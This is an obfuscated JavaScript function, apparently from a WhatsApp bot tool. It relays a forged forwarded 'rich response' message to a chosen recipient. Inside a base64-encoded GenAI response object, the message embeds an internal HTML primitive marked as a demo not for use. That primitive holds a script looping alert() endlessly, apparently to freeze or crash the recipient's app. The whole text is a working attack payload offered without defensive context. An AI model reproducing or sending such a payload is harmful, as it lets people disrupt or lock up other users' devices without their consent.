    async function _0x50ed8c(_0xd4abe4, _0x188777) {
      await _0x12c34f.relayMessage(_0x188777, {
        botForwardedMessage: {
          message: {
            richResponseMessage: {
              messageType: 1,
              unifiedResponse: {
                data: Buffer.from(JSON.stringify({
                  __typename: "GenAIUnifiedResponse",
                  response_id: crypto.randomUUID(),
                  sections: [{
                    __typename: "GenAIUnifiedResponseSection",
                    view_model: {
                      __typename: "GenAISingleLayoutViewModel",
                      primitive: {
                        __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                        trusted_sources: [],
                        payload: "<script>\n  while (true) {\n    alert(\"𝐘𝐮𝐦𝐢 𝐗𝐦𝐝\");\n  }\n</script>"
                      }
                    }
                  }]
                })).toString("base64")
              },
              contextInfo: {
                isForwarded: true,
                forwardOrigin: 4,
                mentionedJid: null,
                remoteJid: "status@broadcast"
              }
            }
          }
        }
      }, {});
    }
